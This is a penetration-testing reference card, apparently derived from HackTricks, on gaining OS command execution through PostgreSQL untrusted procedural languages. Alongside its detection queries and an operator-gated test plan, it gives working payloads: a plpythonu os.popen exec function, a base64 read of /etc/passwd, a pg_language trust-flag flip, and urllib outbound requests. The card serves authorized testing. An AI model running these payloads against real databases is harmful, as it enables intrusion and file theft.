# RCE with PostgreSQL Procedural Languages

`pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md)

> A PostgreSQL foothold with sufficient privilege can define functions in an untrusted procedural language (plpythonu, plperlu, etc.) to run arbitrary OS commands, read/write files, and make outbound requests.

## Fire when you see (fingerprints)
- Authenticated/injected access to a PostgreSQL database
- pg_language lists an untrusted language (lanname ending in 'u': plpythonu, plpython3u, plperlu, pljavaU, plrubyu)
- Superuser or privilege to CREATE EXTENSION / UPDATE pg_language
- \dL * or SELECT lanname,lanpltrusted,lanacl FROM pg_language output


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm PG access (authed or via SQLi) and list procedural languages — `\dL *` or `SELECT lanname,lanpltrusted,lanacl FROM pg_language;` · *expect:* an untrusted `*u` language present (plpythonu/plpython3u/plperlu/pljavaU/plrubyu) **or** superuser able to `CREATE EXTENSION` · *→* pass: P1 · fail: no untrusted PL and no CREATE-EXTENSION right → path closed (try the C-extension card), stop.
- [P0.2] controlled/in-scope DB only; proxy on; **operator fires** each query; capture baseline `pg_language` listing + current-role privileges. Floor: native RCE on the DB host — benign commands only, no reverse shell without explicit operator go, revert any config change.

**P1 · Surface mapping**
- [P1.1] enumerate which `*u` languages exist and each `lanpltrusted` flag — a present untrusted lang is the direct sink; `false` means restricted-until-flipped.
- [P1.2] *do:* `SELECT * FROM information_schema.table_privileges WHERE table_name='pg_language';` · note whether the role can `UPDATE pg_language` (flip path) and whether it is superadmin (CREATE EXTENSION path).
- [P1.3] flag nominally-**trusted** variants too (e.g. a PL/Ruby built without its sandbox) — mark as "test for exec anyway" surfaces.

**P2 · Detection probes**
- [P2.1] *do:* define a benign exec fn in the available untrusted PL — `CREATE OR REPLACE FUNCTION exec(cmd text) RETURNS varchar AS $$ import os; return os.popen(cmd).read() $$ LANGUAGE 'plpythonu'; SELECT exec('id');` · *expect:* `uid=…` returned through the result set = RCE · *→* pass: P3 · fail: lang missing → P2.2 / denied → P2.3.
- [P2.2] *do (lang absent, superadmin):* `CREATE EXTENSION plpythonu;` (or plpython3u/plperlu/…), retry P2.1 · *expect:* extension created, exec returns output · *→* pass: P3 · fail: not superadmin → P2.3.
- [P2.3] *do (present but `lanpltrusted=false`, and you can write pg_language):* `UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu';`, retry P2.1 · *expect:* restriction lifted, exec runs · *→* pass: P3. Floor: this is a config change — revert in P6.

**P3 · Confirmation**
- [P3.1] *do:* deterministic confirm, not echo — `SELECT exec('hostname')` against a known value, or `SELECT exec('nslookup <your-collab>.oast')` · *expect:* matching hostname / OOB DNS hit in **your** collaborator · *→* pass: P4. Floor: benign marker only.

**P4 · Exploitation ladder**
- [P4.1] *do:* confirm OS command exec with one benign marker (`id`/`whoami`/OOB callback) · *expect:* output/callback · *→* **RCE one-shot proof, STOP for the finding.**
- [P4.2] *do:* FS read — the base64 `read()` plpython helper on a single **marker file you placed** · *expect:* b64 bytes returned · *→* demonstrates read; do not harvest third-party data.
- [P4.3] *do:* FS recon to prove capability — `lsdir`(os.walk) / `findw`(os.W_OK) / `get_user`(os.getlogin) from the card's helpers · *expect:* structured listing · *→* capability shown; stop at proof.
- [P4.4] *do:* outbound/SSRF — `req3`/`req2` (urllib `urlopen`) against **your own** collaborator URL · *expect:* request lands in your collaborator = egress from the DB host · *→* demonstrates outbound. Floor: your endpoint only.

**P5 · Escalation & chaining**
- [P5.1] *do (operator-gated):* popen RCE → full OS foothold / local privesc / lateral — **only** with explicit operator approval on a controlled host; otherwise P4.1 is the demonstrated ceiling · floor: ⛔ no reverse shell / lateral against production.
- [P5.2] chain: entry is typically **stacked-query SQLi** (pivot to the SQLi card); cross-ref `rce-with-postgresql-extensions.md` (C-language path when no PL is present but `LANGUAGE C` is allowed) and `pl-pgsql-password-bruteforce.md` for in-DB credential pivots.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline `pg_language` listing, the CREATE FUNCTION (+ any CREATE EXTENSION / UPDATE pg_language step), benign `SELECT exec('id')` + OOB callback (before/after), raw req/resp, collaborator screenshot; record cleanup (DROP the functions, **revert `lanpltrusted`**). Run the 8-gate. Severity = demonstrated ceiling (benign command exec = Critical RCE); do not inflate with an un-fired shell. Note which language + privilege path (direct / CREATE EXTENSION / flip) landed.

**P7 · Write-back**
- record confirmed / refuted (no untrusted PL, no CREATE-EXTENSION right, flip refused) / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; note language + path. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback (`SELECT exec('nslookup <token>.<collab>.oast')`, or the `req3`/`req2` urlopen helper hitting your collector), OR benign read-only command output surfaced through the `RETURNS VARCHAR` result set, appearing ONLY after the malicious `CREATE FUNCTION` and not in the clean baseline — a deterministic value (`SELECT exec('hostname')` vs known) or `uid=`, never a mere echo of input.
- **Success shapes:** per untrusted `*u` language — plpythonu / plpython3u (`os.popen(cmd).read()`), plperlu, plrubyu, pljavaU — output via the result set; outbound/SSRF via `urllib.urlopen` (`req3`/`req2`); file read via the base64 `read()` helper. The three privilege paths all confirm the same primitive: an untrusted PL already present, `CREATE EXTENSION <lang>` (superadmin), or flipping `UPDATE pg_language SET lanpltrusted=true`. Also test a nominally-TRUSTED variant (may be built without its sandbox). A miss on one language/path is not a negative for the others.
- **Benign proof (floor):** read-only marker only — `SELECT exec('id')`→`uid=` or one unique OOB token; one operator-placed marker file for the `read()` helper; your own collaborator URL for the outbound/SSRF rung. ⛔ no reverse shell / local privesc / lateral on production without explicit operator go. Record cleanup (DROP the functions, REVERT any `lanpltrusted` flip). Stop at the first proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — OS command execution on the DB host. The privilege precondition (direct untrusted PL / superadmin / pg_language-write) and the SQLi entry are recorded separately, not folded into the band; do not inflate with an un-fired shell.
- **Fallback:** clean deterministic oracle (OOB token callback or benign per-engine command output).

**Dedup:** per-input · key = each PostgreSQL foothold (host + authed/injected entry) reaching OS command exec — language + privilege path {direct | CREATE EXTENSION | lanpltrusted-flip} recorded, not a separate finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- \dL * to list procedural languages
- SELECT lanname,lanpltrusted,lanacl FROM pg_language;
- SELECT * FROM information_schema.table_privileges WHERE table_name = 'pg_language'; to check write perms
- Check even nominally 'trusted' variants for code execution (untrusted variants may be compiled without restrictions)


## Exploitation
- Create a function in plpythonu/plpython3u returning os.popen(cmd).read() (or os.execve) and SELECT it for RCE
- File read: plpython function base64-encoding open(path).read() -> SELECT read('/etc/passwd')
- Filesystem recon functions: list dir (os.walk), find writable folders (os.W_OK), find executables (os.X_OK), find file by name/substring, get OS user (os.getlogin), get file perms (os.stat)
- SSRF/outbound request: plpython function using urllib.urlopen / urllib.request.urlopen -> SELECT req3('https://...')


## Escalation
- If an interesting language is installed but untrusted (lanpltrusted=false): UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu' to remove restrictions
- If language not present: CREATE EXTENSION plpythonu/plpython3u/plperlu/pljavaU/plrubyu (requires superadmin)
- popen RCE -> full OS command execution -> local privilege escalation / lateral movement


## Bypasses
- Trusted-variant restriction bypass by flipping lanpltrusted=true
- Trusted PL variants may be compiled without their normal sandbox (e.g. untrusted PL/Ruby install) — test RCE even on 'trusted' installs


## Payloads
```
CREATE OR REPLACE FUNCTION exec(cmd text) RETURNS varchar AS $$ import os; return os.popen(cmd).read() $$ LANGUAGE 'plpythonu'; SELECT exec('ls');
SELECT read('/etc/passwd'); -- base64 file read via plpython
UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu';
CREATE EXTENSION plpythonu;
req3 plpython function using urllib.request.urlopen for outbound/SSRF
```


## Tools
- psql


## Notes
- Untrusted languages are the '*u'-suffixed flavours and are the ones enabling os/file/network access
- Function bodies shown use RETURNS VARCHAR(65535) stable to surface command output back through the SQL result


## Related
- pl-pgsql-password-bruteforce.md (pgSQL)
- rce-with-postgresql-extensions.md (C language extension RCE)
